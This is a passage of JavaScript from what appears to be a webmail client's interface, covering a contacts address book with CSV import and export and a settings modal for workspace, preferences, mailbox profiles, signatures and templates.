        : '<div class="wmc-empty"><div class="wmc-empty-title">No contacts yet</div><div class="wmc-empty-hint">Add a contact or import CSV rows to use recipient autocomplete in Compose.</div></div>');
    openModal({
      kind: 'contacts',
      title: 'Contacts',
      bodyHtml: bodyHtml,
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-modal-cancel="1">Close</button>',
      onOpen: function (modalBody, modalFoot) {
        var closeButton = modalFoot.querySelector('[data-modal-cancel]');
        if (closeButton) closeButton.addEventListener('click', closeModal);
        var searchInput = modalBody.querySelector('#wmc-contacts-search');
        if (searchInput) {
          searchInput.addEventListener('input', function () {
            contactsModalState.searchQuery = searchInput.value;
            var loweredSearch = searchInput.value.trim().toLowerCase();
            var contactRows = modalBody.querySelectorAll('[data-contact-row]');
            for (var rowIndex = 0; rowIndex < contactRows.length; rowIndex += 1) {
              var haystack = contactRows[rowIndex].getAttribute('data-contact-search') || '';
              contactRows[rowIndex].style.display = (!loweredSearch || haystack.indexOf(loweredSearch) !== -1) ? '' : 'none';
            }
          });
        }
        var addButton = modalBody.querySelector('#wmc-contact-add-btn');
        if (addButton) addButton.addEventListener('click', function () {
          contactsModalState = { view: 'form', editingContactId: '', searchQuery: contactsModalState.searchQuery };
          renderContactsModal();
        });
        var importButton = modalBody.querySelector('#wmc-contact-import-btn');
        if (importButton) importButton.addEventListener('click', function () {
          contactsModalState.view = 'import';
          renderContactsModal();
        });
        var exportButton = modalBody.querySelector('#wmc-contact-export-btn');
        if (exportButton) exportButton.addEventListener('click', function () {
          contactsModalState.view = 'export';
          renderContactsModal();
        });
        modalBody.querySelectorAll('[data-contact-edit]').forEach(function (button) {
          button.addEventListener('click', function () {
            contactsModalState = { view: 'form', editingContactId: button.getAttribute('data-contact-edit'), searchQuery: contactsModalState.searchQuery };
            renderContactsModal();
          });
        });
        modalBody.querySelectorAll('[data-contact-delete]').forEach(function (button) {
          button.addEventListener('click', function () {
            requestDeleteContact(button.getAttribute('data-contact-delete'));
          });
        });
      }
    });
  }

  function setInlineNote(noteElement, messageText, isError) {
    if (!noteElement) { showToast(messageText, isError ? 'error' : 'info'); return; }
    noteElement.hidden = false;
    noteElement.textContent = messageText;
    noteElement.classList.toggle('wmc-compose-note-error', !!isError);
  }

  function renderContactForm() {
    var editingContact = workspaceState.contacts.find(function (contact) { return contact.id === contactsModalState.editingContactId; }) || null;
    var isEditing = !!editingContact;
    var primaryEmail = editingContact && editingContact.emails.length ? editingContact.emails[0] : '';
    var extraEmails = editingContact ? editingContact.emails.slice(1).join(', ') : '';
    var bodyHtml = '<div class="wmc-form-grid">' +
        '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-contact-first-name">First name</label><input id="wmc-contact-first-name" class="wmc-input" type="text" value="' + escapeHtmlText(editingContact ? editingContact.firstName : '') + '" /></div>' +
        '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-contact-last-name">Last name</label><input id="wmc-contact-last-name" class="wmc-input" type="text" value="' + escapeHtmlText(editingContact ? editingContact.lastName : '') + '" /></div>' +
        '<div class="wmc-form-field wmc-form-field-full"><label class="wmc-form-label" for="wmc-contact-display-name">Display name</label><input id="wmc-contact-display-name" class="wmc-input" type="text" value="' + escapeHtmlText(editingContact ? editingContact.displayName : '') + '" placeholder="Used for recipient suggestions" /></div>' +
        '<div class="wmc-form-field wmc-form-field-full"><label class="wmc-form-label" for="wmc-contact-email">Email</label><input id="wmc-contact-email" class="wmc-input" type="email" value="' + escapeHtmlText(primaryEmail) + '" placeholder="name@example.com" /></div>' +
        '<div class="wmc-form-field wmc-form-field-full"><label class="wmc-form-label" for="wmc-contact-extra-emails">Additional emails (comma separated)</label><input id="wmc-contact-extra-emails" class="wmc-input" type="text" value="' + escapeHtmlText(extraEmails) + '" /></div>' +
        '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-contact-phone">Phone</label><input id="wmc-contact-phone" class="wmc-input" type="text" value="' + escapeHtmlText(editingContact ? editingContact.phone : '') + '" /></div>' +
        '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-contact-company">Company</label><input id="wmc-contact-company" class="wmc-input" type="text" value="' + escapeHtmlText(editingContact ? editingContact.company : '') + '" /></div>' +
        '<div class="wmc-form-field wmc-form-field-full"><label class="wmc-form-label" for="wmc-contact-job-title">Job title</label><input id="wmc-contact-job-title" class="wmc-input" type="text" value="' + escapeHtmlText(editingContact ? editingContact.jobTitle : '') + '" /></div>' +
        '<div class="wmc-form-field wmc-form-field-full"><label class="wmc-form-label" for="wmc-contact-notes">Notes</label><textarea id="wmc-contact-notes" class="wmc-textarea" rows="3">' + escapeHtmlText(editingContact ? editingContact.notes : '') + '</textarea></div>' +
      '</div>' +
      '<div class="wmc-compose-note" id="wmc-contact-form-note" hidden></div>';
    openModal({
      kind: 'contacts-form',
      title: isEditing ? 'Edit contact' : 'Add contact',
      bodyHtml: bodyHtml,
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-contact-back="1">Back to list</button>' +
        '<button type="button" class="wmc-btn wmc-btn-primary" data-contact-save="1"' + (permissions.canEdit ? '' : ' disabled') + '>Save contact</button>',
      onOpen: function (modalBody, modalFoot) {
        var backButton = modalFoot.querySelector('[data-contact-back]');
        if (backButton) backButton.addEventListener('click', function () {
          contactsModalState.view = 'list';
          contactsModalState.editingContactId = '';
          renderContactsModal();
        });
        var saveButton = modalFoot.querySelector('[data-contact-save]');
        if (saveButton) saveButton.addEventListener('click', saveContactForm);
      }
    });
  }

  function saveContactForm() {
    if (!permissions.canEdit) { showToast('Read-only session.', 'warning'); return; }
    var contactId = contactsModalState.editingContactId || generateId('contact');
    var existingContact = workspaceState.contacts.find(function (contact) { return contact.id === contactId; }) || null;
    var formNote = byId('wmc-contact-form-note');
    var firstName = asTrimmedString(byId('wmc-contact-first-name').value);
    var lastName = asTrimmedString(byId('wmc-contact-last-name').value);
    var displayName = asTrimmedString(byId('wmc-contact-display-name').value) || (firstName + ' ' + lastName).trim();
    var primaryEmail = asTrimmedString(byId('wmc-contact-email').value).toLowerCase();
    var extraEmailsText = byId('wmc-contact-extra-emails').value;
    var rawEmails = [primaryEmail].concat(extraEmailsText.split(/[,;]+/).map(function (token) { return token.trim().toLowerCase(); }));
    var emails = [];
    var invalidEmails = [];
    rawEmails.forEach(function (email) {
      if (!email) return;
      if (!EMAIL_ADDRESS_PATTERN.test(email)) { invalidEmails.push(email); return; }
      if (emails.indexOf(email) === -1) emails.push(email);
    });
    if (invalidEmails.length) { setInlineNote(formNote, 'Invalid email: ' + invalidEmails.join(', '), true); return; }
    if (!displayName && !emails.length) { setInlineNote(formNote, 'Add a display name or at least one email address.', true); return; }
    if (!existingContact && workspaceState.contacts.length >= WORKSPACE_MAX_CONTACTS) {
      setInlineNote(formNote, 'The contact limit is reached (500 contacts). Delete a contact before adding another.', true);
      return;
    }
    var contactRecord = {
      id: contactId,
      displayName: displayName.slice(0, 120),
      firstName: firstName.slice(0, 80),
      lastName: lastName.slice(0, 80),
      emails: emails,
      phone: asTrimmedString(byId('wmc-contact-phone').value).slice(0, 40),
      company: asTrimmedString(byId('wmc-contact-company').value).slice(0, 120),
      jobTitle: asTrimmedString(byId('wmc-contact-job-title').value).slice(0, 120),
      notes: asString(byId('wmc-contact-notes').value).slice(0, 1000),
      updatedAt: nowIsoString()
    };
    var changeSaved = runWorkspaceTransaction(function () {
      var existingIndex = workspaceState.contacts.findIndex(function (contact) { return contact.id === contactId; });
      if (existingIndex === -1) workspaceState.contacts.unshift(contactRecord);
      else workspaceState.contacts[existingIndex] = contactRecord;
    });
    if (!changeSaved) return;
    contactsModalState.view = 'list';
    contactsModalState.editingContactId = '';
    renderContactsModal();
    showToast(existingContact ? 'Contact updated.' : 'Contact added.', 'success');
  }

  function requestDeleteContact(contactId) {
    if (!permissions.canEdit) { showToast('Read-only session.', 'warning'); return; }
    var contact = workspaceState.contacts.find(function (candidate) { return candidate.id === contactId; });
    if (!contact) return;
    openConfirmModal({
      title: 'Delete contact?',
      bodyHtml: '<p class="wmc-confirm-text">Delete <strong>' + escapeHtmlText(contact.displayName || contact.emails[0] || 'this contact') + '</strong> from the address book?</p>',
      confirmLabel: 'Delete',
      danger: true,
      onConfirm: function () {
        var changeSaved = runWorkspaceTransaction(function () {
          workspaceState.contacts = workspaceState.contacts.filter(function (candidate) { return candidate.id !== contactId; });
        });
        if (!changeSaved) return;
        contactsModalState.view = 'list';
        renderContactsModal();
        showToast('Contact deleted.', 'success');
      }
    });
  }

  function csvEscapeField(value) {
    var text = asString(value);
    if (/[",\r\n]/.test(text)) return '"' + text.replace(/"/g, '""') + '"';
    return text;
  }

  function buildContactsCsvText() {
    var headerLine = 'displayName,firstName,lastName,emails,phone,company,jobTitle,notes';
    var dataLines = workspaceState.contacts.map(function (contact) {
      return [
        contact.displayName, contact.firstName, contact.lastName, contact.emails.join(';'),
        contact.phone, contact.company, contact.jobTitle, contact.notes
      ].map(csvEscapeField).join(',');
    });
    return [headerLine].concat(dataLines).join('\r\n');
  }

  function parseCsvRows(csvText) {
    var rows = [];
    var currentRow = [];
    var currentField = '';
    var inQuotes = false;
    var text = asString(csvText);
    for (var charIndex = 0; charIndex < text.length; charIndex += 1) {
      var character = text.charAt(charIndex);
      if (inQuotes) {
        if (character === '"') {
          if (text.charAt(charIndex + 1) === '"') { currentField += '"'; charIndex += 1; }
          else inQuotes = false;
        } else {
          currentField += character;
        }
        continue;
      }
      if (character === '"') { inQuotes = true; continue; }
      if (character === ',') { currentRow.push(currentField); currentField = ''; continue; }
      if (character === '\r') continue;
      if (character === '\n') {
        currentRow.push(currentField);
        rows.push(currentRow);
        currentRow = [];
        currentField = '';
        continue;
      }
      currentField += character;
    }
    if (currentField.length || currentRow.length) {
      currentRow.push(currentField);
      rows.push(currentRow);
    }
    return rows.filter(function (row) {
      return row.some(function (field) { return field.trim().length > 0; });
    });
  }

  function renderContactExport() {
    var csvText = buildContactsCsvText();
    openModal({
      kind: 'contacts-export',
      title: 'Export contacts as CSV',
      bodyHtml: '<p class="wmc-section-hint">Copy the CSV below. Header row: displayName, firstName, lastName, emails, phone, company, jobTitle, notes. Multiple emails are separated with a semicolon.</p>' +
        '<textarea class="wmc-textarea" id="wmc-contact-export-text" rows="10" readonly="readonly">' + escapeHtmlText(csvText) + '</textarea>',
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-contact-back="1">Back to list</button>' +
        '<button type="button" class="wmc-btn wmc-btn-primary" data-contact-copy="1">Copy CSV</button>',
      onOpen: function (modalBody, modalFoot) {
        var backButton = modalFoot.querySelector('[data-contact-back]');
        if (backButton) backButton.addEventListener('click', function () {
          contactsModalState.view = 'list';
          renderContactsModal();
        });
        var copyButton = modalFoot.querySelector('[data-contact-copy]');
        if (copyButton) copyButton.addEventListener('click', function () {
          var exportTextarea = byId('wmc-contact-export-text');
          if (!exportTextarea) return;
          exportTextarea.focus();
          exportTextarea.select();
          var copied = false;
          try {
            if (navigator.clipboard && typeof navigator.clipboard.writeText === 'function') {
              navigator.clipboard.writeText(exportTextarea.value);
              copied = true;
            }
          } catch (error) { copied = false; }
          if (!copied) {
            try { copied = document.execCommand('copy'); } catch (error) { copied = false; }
          }
          showToast(copied ? 'CSV copied to the clipboard.' : 'Select the CSV text and copy it manually.', copied ? 'success' : 'warning');
        });
      }
    });
  }

  function renderContactImport() {
    openModal({
      kind: 'contacts-import',
      title: 'Import contacts from CSV',
      bodyHtml: '<p class="wmc-section-hint">Paste CSV rows. Supported header: <code>displayName, firstName, lastName, emails, phone, company, jobTitle, notes</code> (emails separated by a semicolon). A simple <code>name, email</code> format also works. Rows without a name or valid email, duplicates, and rows over the 500-contact limit are skipped.</p>' +
        '<textarea class="wmc-textarea" id="wmc-contact-import-text" rows="9" placeholder="displayName,emails,company&#10;Jordan Lee,jordan.lee@example.com,Example Retail"></textarea>' +
        '<div class="wmc-compose-note" id="wmc-contact-import-note" hidden></div>',
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-contact-back="1">Back to list</button>' +
        '<button type="button" class="wmc-btn wmc-btn-primary" data-contact-import-run="1"' + (permissions.canEdit ? '' : ' disabled') + '>Import contacts</button>',
      onOpen: function (modalBody, modalFoot) {
        var backButton = modalFoot.querySelector('[data-contact-back]');
        if (backButton) backButton.addEventListener('click', function () {
          contactsModalState.view = 'list';
          renderContactsModal();
        });
        var importButton = modalFoot.querySelector('[data-contact-import-run]');
        if (importButton) importButton.addEventListener('click', runContactCsvImport);
      }
    });
  }

  function runContactCsvImport() {
    if (!permissions.canEdit) { showToast('Read-only session.', 'warning'); return; }
    var csvText = byId('wmc-contact-import-text') ? byId('wmc-contact-import-text').value : '';
    var rows = parseCsvRows(csvText);
    var importNote = byId('wmc-contact-import-note');
    if (!rows.length) { setInlineNote(importNote, 'Paste at least one CSV row.', true); return; }
    var knownColumnNames = ['displayname', 'firstname', 'lastname', 'emails', 'email', 'name', 'phone', 'company', 'jobtitle', 'notes'];
    var firstRowLooksLikeHeader = rows[0].some(function (field) {
      var normalizedField = field.trim().toLowerCase().replace(/[\s_-]+/g, '');
      return knownColumnNames.indexOf(normalizedField) !== -1;
    });
    var headerFields = [];
    var dataRows = rows;
    if (firstRowLooksLikeHeader) {
      headerFields = rows[0].map(function (field) { return field.trim().toLowerCase().replace(/[\s_-]+/g, ''); });
      dataRows = rows.slice(1);
    }
    var remainingSlots = WORKSPACE_MAX_CONTACTS - workspaceState.contacts.length;
    if (remainingSlots <= 0) {
      setInlineNote(importNote, 'The contact limit is reached (500 contacts). Delete contacts before importing.', true);
      return;
    }
    var knownEmails = {};
    workspaceState.contacts.forEach(function (contact) {
      contact.emails.forEach(function (email) { knownEmails[email] = true; });
    });
    var importedContacts = [];
    var skippedCount = 0;
    dataRows.forEach(function (rowFields) {
      var record = {};
      if (headerFields.length) {
        for (var columnIndex = 0; columnIndex < headerFields.length; columnIndex += 1) {
          record[headerFields[columnIndex]] = (rowFields[columnIndex] || '').trim();
        }
      } else if (rowFields.length >= 2) {
        record.name = rowFields[0].trim();
        record.email = rowFields[1].trim();
        record.company = (rowFields[2] || '').trim();
        record.phone = (rowFields[3] || '').trim();
        record.jobTitle = (rowFields[4] || '').trim();
      } else {
        record.name = (rowFields[0] || '').trim();
      }
      var emailSource = record.emails || record.email || '';
      var emailCandidates = emailSource.split(/[;,]+/).map(function (email) { return email.trim().toLowerCase(); }).filter(Boolean);
      var contactEmails = emailCandidates.filter(function (email) { return EMAIL_ADDRESS_PATTERN.test(email); });
      var displayName = record.displayname || record.name || ((record.firstname || '') + ' ' + (record.lastname || '')).trim();
      if (!displayName && !contactEmails.length) { skippedCount += 1; return; }
      if (!contactEmails.length && emailCandidates.length) { skippedCount += 1; return; }
      var isDuplicate = contactEmails.some(function (email) { return knownEmails[email]; });
      if (isDuplicate) { skippedCount += 1; return; }
      if (importedContacts.length >= remainingSlots) { skippedCount += 1; return; }
      contactEmails.forEach(function (email) { knownEmails[email] = true; });
      importedContacts.push({
        id: generateId('contact'),
        displayName: (displayName || contactEmails[0]).slice(0, 120),
        firstName: (record.firstname || '').slice(0, 80),
        lastName: (record.lastname || '').slice(0, 80),
        emails: contactEmails.slice(0, 5),
        phone: (record.phone || '').slice(0, 40),
        company: (record.company || '').slice(0, 120),
        jobTitle: (record.jobtitle || '').slice(0, 120),
        notes: (record.notes || '').slice(0, 1000),
        updatedAt: nowIsoString()
      });
    });
    if (!importedContacts.length) {
      setInlineNote(importNote, 'No contacts were imported. ' + skippedCount + ' row(s) were skipped (missing or invalid email, duplicate, or over the limit).', true);
      return;
    }
    var changeSaved = runWorkspaceTransaction(function () {
      workspaceState.contacts = importedContacts.concat(workspaceState.contacts).slice(0, WORKSPACE_MAX_CONTACTS);
    });
    if (!changeSaved) return;
    contactsModalState.view = 'list';
    renderContactsModal();
    showToast('Imported ' + importedContacts.length + ' contact(s).', 'success');
  }

  /* ── Settings: workspace, preferences, profiles, signatures, templates ── */
  var TIMEZONE_OPTIONS = ['UTC', 'America/Toronto', 'America/New_York', 'America/Chicago', 'America/Denver', 'America/Los_Angeles', 'Europe/London', 'Europe/Paris', 'Europe/Berlin', 'Europe/Istanbul', 'Asia/Dubai', 'Asia/Kolkata', 'Asia/Singapore', 'Asia/Tokyo', 'Australia/Sydney'];

  function openSettingsModal() {
    settingsModalState = { view: 'main', editingSignatureId: '', editingTemplateId: '' };
    renderSettingsModal();
  }

  function renderSettingsModal() {
    if (!workspaceState) return;
    if (settingsModalState.view === 'signature-form') { renderSignatureForm(); return; }
    if (settingsModalState.view === 'template-form') { renderTemplateForm(); return; }
    renderSettingsMain();
  }

  function buildSelectOptionsMarkup(optionsList, selectedValue) {
    return optionsList.map(function (option) {
      return '<option value="' + escapeHtmlText(option.value) + '"' + (String(option.value) === String(selectedValue) ? ' selected' : '') + '>' + escapeHtmlText(option.label) + '</option>';
    }).join('');
  }

  function renderSettingsMain() {
    var workspace = workspaceState.workspace;
    var preferences = workspaceState.preferences;
    var disabledAttribute = permissions.canEdit ? '' : ' disabled';

    var timezoneValues = TIMEZONE_OPTIONS.indexOf(workspace.timezone) === -1 ? TIMEZONE_OPTIONS.concat([workspace.timezone]) : TIMEZONE_OPTIONS;
    var timezoneOptionsMarkup = buildSelectOptionsMarkup(timezoneValues.map(function (zone) { return { value: zone, label: zone }; }), workspace.timezone);
    var themeOptionsMarkup = buildSelectOptionsMarkup([
      { value: 'light', label: 'Light' }, { value: 'dark', label: 'Dark' }, { value: 'auto', label: 'Auto (system)' }
    ], workspace.theme);
    var refreshOptionsMarkup = buildSelectOptionsMarkup([
      { value: 0, label: 'Off' }, { value: 60, label: 'Every 60 seconds' }, { value: 120, label: 'Every 2 minutes' }, { value: 300, label: 'Every 5 minutes' }
    ], preferences.autoRefreshSeconds);
    var pageSizeOptionsMarkup = buildSelectOptionsMarkup([
      { value: 25, label: '25 messages' }, { value: 50, label: '50 messages' }, { value: 100, label: '100 messages' }
    ], preferences.pageSize);

    var connectionNoteText = connectorState.available
      ? connectorState.connections.length + ' connection(s) discovered through the CMS (tool.requestConnections). Connect OpenSRS in Settings, External Connections on the CMS side.'
      : 'Connection discovery is not available (tool.requestConnections: ' + (connectorState.errorCode || 'not_configured') + '). Local mock profiles still work.';

    var profileRowsMarkup = workspaceState.mailboxProfiles.map(function (profile) {
      var providerRegistered = !!getProviderDescriptor(profile.provider);
      var connection = findDiscoveredConnection(profile.connectionId);
      var connectionStatus = connection ? connection.status : (profile.provider === 'mock' ? 'mock' : 'not discovered');
      return '<div class="wmc-list-row">' +
        '<div class="wmc-list-row-main">' +
          '<div class="wmc-list-row-title">' + escapeHtmlText(profile.displayName) + '</div>' +
          '<div class="wmc-list-row-sub">' + escapeHtmlText(profile.accountName) + ' - provider ' + escapeHtmlText(profile.provider) +
            ' - connection ' + escapeHtmlText(profile.connectionId || 'none') + ' - cluster ' + escapeHtmlText(profile.cluster) + '</div>' +
        '</div>' +
        '<div class="wmc-list-row-actions">' +
          '<span class="wmc-badge ' + (providerRegistered ? 'wmc-badge-ok' : 'wmc-badge-warn') + '">' + escapeHtmlText(connectionStatus) + '</span>' +
          (permissions.canEdit && workspaceState.mailboxProfiles.length > 1
            ? '<button type="button" class="wmc-btn wmc-btn-danger-ghost wmc-btn-xs" data-profile-remove="' + escapeHtmlText(profile.id) + '">Remove</button>'
            : '') +
        '</div></div>';
    }).join('');

    var availableConnections = connectorState.connections.filter(function (connection) {
      if (!getProviderDescriptor(connection.provider)) return false;
      if (!isConnectionUsable(connection)) return false;
      return !workspaceState.mailboxProfiles.some(function (profile) { return profile.connectionId === connection.connectionId; });
    });
    var addProfileMarkup = '';
    if (permissions.canEdit && availableConnections.length && workspaceState.mailboxProfiles.length < WORKSPACE_MAX_PROFILES) {
      addProfileMarkup = '<div class="wmc-list-row-actions" style="margin-top:6px;">' + availableConnections.map(function (connection) {
        var connectionLabel = connection.label || connection.accountName || connection.connectionId;
        return '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-sm" data-profile-add-connection="' + escapeHtmlText(connection.connectionId) + '">Link: ' + escapeHtmlText(connectionLabel) + '</button>';
      }).join('') + '</div>';
    }

    var signatureRowsMarkup = workspaceState.signatures.length ? workspaceState.signatures.map(function (signature) {
      return '<div class="wmc-list-row">' +
        '<div class="wmc-list-row-main">' +
          '<div class="wmc-list-row-title">' + escapeHtmlText(signature.name) + (signature.isDefault ? ' <span class="wmc-badge wmc-badge-ok">Default</span>' : '') + '</div>' +
          '<div class="wmc-list-row-sub">' + escapeHtmlText(snippetOf(signature.content, 90)) + '</div>' +
        '</div>' +
        '<div class="wmc-list-row-actions">' +
          (permissions.canEdit
            ? '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-xs" data-signature-edit="' + escapeHtmlText(signature.id) + '">Edit</button>' +
              (signature.isDefault ? '' : '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-xs" data-signature-default="' + escapeHtmlText(signature.id) + '">Make default</button>') +
              '<button type="button" class="wmc-btn wmc-btn-danger-ghost wmc-btn-xs" data-signature-delete="' + escapeHtmlText(signature.id) + '">Delete</button>'
            : '') +
        '</div></div>';
    }).join('') : '<p class="wmc-section-hint">No signatures yet.</p>';

    var templateRowsMarkup = workspaceState.templates.length ? workspaceState.templates.map(function (template) {
      return '<div class="wmc-list-row">' +
        '<div class="wmc-list-row-main">' +
          '<div class="wmc-list-row-title">' + escapeHtmlText(template.name) + '</div>' +
          '<div class="wmc-list-row-sub">' + escapeHtmlText(template.subject || '(no subject)') + '</div>' +
        '</div>' +
        '<div class="wmc-list-row-actions">' +
          (permissions.canEdit
            ? '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-xs" data-template-edit="' + escapeHtmlText(template.id) + '">Edit</button>' +
              '<button type="button" class="wmc-btn wmc-btn-danger-ghost wmc-btn-xs" data-template-delete="' + escapeHtmlText(template.id) + '">Delete</button>'
            : '') +
        '</div></div>';
    }).join('') : '<p class="wmc-section-hint">No templates yet.</p>';

    var workspaceBytes = estimateWorkspaceBytes();
    var workspacePercent = Math.min(100, (workspaceBytes / WORKSPACE_HARD_LIMIT_BYTES) * 100);

    var bodyHtml =
      '<section class="wmc-section">' +
        '<h3 class="wmc-section-title">Workspace</h3>' +
        '<div class="wmc-form-grid">' +
          '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-settings-title">Workspace title</label>' +
            '<input id="wmc-settings-title" class="wmc-input" type="text" value="' + escapeHtmlText(workspace.title) + '"' + disabledAttribute + ' /></div>' +
          '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-settings-timezone">Timezone</label>' +
            '<select id="wmc-settings-timezone" class="wmc-select"' + disabledAttribute + '>' + timezoneOptionsMarkup + '</select></div>' +
          '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-settings-theme">Theme</label>' +
            '<select id="wmc-settings-theme" class="wmc-select"' + disabledAttribute + '>' + themeOptionsMarkup + '</select></div>' +
          '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-settings-page-size">Messages per page</label>' +
            '<select id="wmc-settings-page-size" class="wmc-select"' + disabledAttribute + '>' + pageSizeOptionsMarkup + '</select></div>' +
          '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-settings-refresh">Auto refresh (visible tab)</label>' +
            '<select id="wmc-settings-refresh" class="wmc-select"' + disabledAttribute + '>' + refreshOptionsMarkup + '</select></div>' +
        '</div>' +
      '</section>' +
      '<section class="wmc-section">' +
        '<h3 class="wmc-section-title">Preferences</h3>' +
        '<div class="wmc-form-toggle-row">' +
          '<label class="wmc-check-label"><input type="checkbox" id="wmc-settings-block-remote"' + (preferences.blockRemoteImages ? ' checked="checked"' : '') + disabledAttribute + ' /> Block remote images by default</label>' +
          '<label class="wmc-check-label"><input type="checkbox" id="wmc-settings-signature-on-reply"' + (preferences.signatureOnReply ? ' checked="checked"' : '') + disabledAttribute + ' /> Add the default signature to replies</label>' +
          '<label class="wmc-check-label"><input type="checkbox" id="wmc-settings-confirm-delete"' + (preferences.confirmBeforeDelete ? ' checked="checked"' : '') + disabledAttribute + ' /> Ask before deleting messages</label>' +
        '</div>' +
      '</section>' +
      '<section class="wmc-section">' +
        '<h3 class="wmc-section-title">Mailbox profiles</h3>' +
        '<p class="wmc-section-hint">' + escapeHtmlText(connectionNoteText) + ' Profiles store a connection reference only - never a password.</p>' +
        profileRowsMarkup + addProfileMarkup +
      '</section>' +
      '<section class="wmc-section">' +
        '<div class="wmc-list-actions" style="justify-content:space-between;margin-bottom:8px;">' +
          '<h3 class="wmc-section-title" style="margin:0;">Signatures</h3>' +
          (permissions.canEdit ? '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-sm" data-signature-add="1">Add signature</button>' : '') +
        '</div>' +
        signatureRowsMarkup +
      '</section>' +
      '<section class="wmc-section">' +
        '<div class="wmc-list-actions" style="justify-content:space-between;margin-bottom:8px;">' +
          '<h3 class="wmc-section-title" style="margin:0;">Templates</h3>' +
          (permissions.canEdit ? '<button type="button" class="wmc-btn wmc-btn-ghost wmc-btn-sm" data-template-add="1">Add template</button>' : '') +
        '</div>' +
        templateRowsMarkup +
      '</section>' +
      '<section class="wmc-section">' +
        '<h3 class="wmc-section-title">Workspace value budget</h3>' +
        '<div class="wmc-storage-bar"><div class="wmc-storage-fill' + (workspaceBytes >= WORKSPACE_WARN_BYTES ? ' wmc-storage-fill-high' : '') + '" style="width:' + workspacePercent.toFixed(1) + '%"></div></div>' +
        '<div class="wmc-budget-line"><span>Workspace value: ' + escapeHtmlText(formatBytes(workspaceBytes)) + ' of 1 MiB (' + workspacePercent.toFixed(1) + '%)</span><span>Hard caps: 500 contacts, 50 drafts, 10 signatures, 30 templates, 10 profiles</span></div>' +
      '</section>';

    openModal({
      kind: 'settings',
      title: 'Settings',
      bodyHtml: bodyHtml,
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-modal-cancel="1">Close</button>' +
        (permissions.canEdit ? '<button type="button" class="wmc-btn wmc-btn-primary" data-settings-save="1">Save settings</button>' : ''),
      onOpen: function (modalBody, modalFoot) {
        var closeButton = modalFoot.querySelector('[data-modal-cancel]');
        if (closeButton) closeButton.addEventListener('click', closeModal);
        var saveButton = modalFoot.querySelector('[data-settings-save]');
        if (saveButton) saveButton.addEventListener('click', function () {
          var settingsSaved = saveSettingsForm();
          if (!settingsSaved) return;
          closeModal();
          showToast('Settings saved.', 'success');
        });
        modalBody.querySelectorAll('[data-profile-add-connection]').forEach(function (button) {
          button.addEventListener('click', function () { addProfileFromConnection(button.getAttribute('data-profile-add-connection')); });
        });
        modalBody.querySelectorAll('[data-profile-remove]').forEach(function (button) {
          button.addEventListener('click', function () { removeMailboxProfile(button.getAttribute('data-profile-remove')); });
        });
        modalBody.querySelectorAll('[data-signature-add]').forEach(function (button) {
          button.addEventListener('click', function () {
            settingsModalState.view = 'signature-form';
            settingsModalState.editingSignatureId = '';
            renderSettingsModal();
          });
        });
        modalBody.querySelectorAll('[data-signature-edit]').forEach(function (button) {
          button.addEventListener('click', function () {
            settingsModalState.view = 'signature-form';
            settingsModalState.editingSignatureId = button.getAttribute('data-signature-edit');
            renderSettingsModal();
          });
        });
        modalBody.querySelectorAll('[data-signature-default]').forEach(function (button) {
          button.addEventListener('click', function () { makeDefaultSignature(button.getAttribute('data-signature-default')); });
        });
        modalBody.querySelectorAll('[data-signature-delete]').forEach(function (button) {
          button.addEventListener('click', function () { requestDeleteSignature(button.getAttribute('data-signature-delete')); });
        });
        modalBody.querySelectorAll('[data-template-add]').forEach(function (button) {
          button.addEventListener('click', function () {
            settingsModalState.view = 'template-form';
            settingsModalState.editingTemplateId = '';
            renderSettingsModal();
          });
        });
        modalBody.querySelectorAll('[data-template-edit]').forEach(function (button) {
          button.addEventListener('click', function () {
            settingsModalState.view = 'template-form';
            settingsModalState.editingTemplateId = button.getAttribute('data-template-edit');
            renderSettingsModal();
          });
        });
        modalBody.querySelectorAll('[data-template-delete]').forEach(function (button) {
          button.addEventListener('click', function () { requestDeleteTemplate(button.getAttribute('data-template-delete')); });
        });
      }
    });
  }

  function saveSettingsForm() {
    var settingsSaved = runWorkspaceTransaction(function () {
      var titleInput = byId('wmc-settings-title');
      var timezoneSelect = byId('wmc-settings-timezone');
      var themeSelect = byId('wmc-settings-theme');
      var blockRemoteCheckbox = byId('wmc-settings-block-remote');
      var signatureOnReplyCheckbox = byId('wmc-settings-signature-on-reply');
      var confirmDeleteCheckbox = byId('wmc-settings-confirm-delete');
      var refreshSelect = byId('wmc-settings-refresh');
      var pageSizeSelect = byId('wmc-settings-page-size');
      workspaceState.workspace.title = asTrimmedString(titleInput ? titleInput.value : '').slice(0, 120) || workspaceState.workspace.title;
      workspaceState.workspace.timezone = asTrimmedString(timezoneSelect ? timezoneSelect.value : '') || 'UTC';
      workspaceState.workspace.theme = (themeSelect && ['light', 'dark', 'auto'].indexOf(themeSelect.value) !== -1) ? themeSelect.value : workspaceState.workspace.theme;
      workspaceState.preferences.blockRemoteImages = !!(blockRemoteCheckbox && blockRemoteCheckbox.checked);
      workspaceState.preferences.signatureOnReply = !!(signatureOnReplyCheckbox && signatureOnReplyCheckbox.checked);
      workspaceState.preferences.confirmBeforeDelete = !!(confirmDeleteCheckbox && confirmDeleteCheckbox.checked);
      workspaceState.preferences.autoRefreshSeconds = parseInt(refreshSelect ? refreshSelect.value : '0', 10) || 0;
      workspaceState.preferences.pageSize = parseInt(pageSizeSelect ? pageSizeSelect.value : String(DEFAULT_PAGE_SIZE), 10) || DEFAULT_PAGE_SIZE;
    });
    if (!settingsSaved) return false;
    workspaceState.preferences = normalizePreferences(workspaceState.preferences);
    applyTheme();
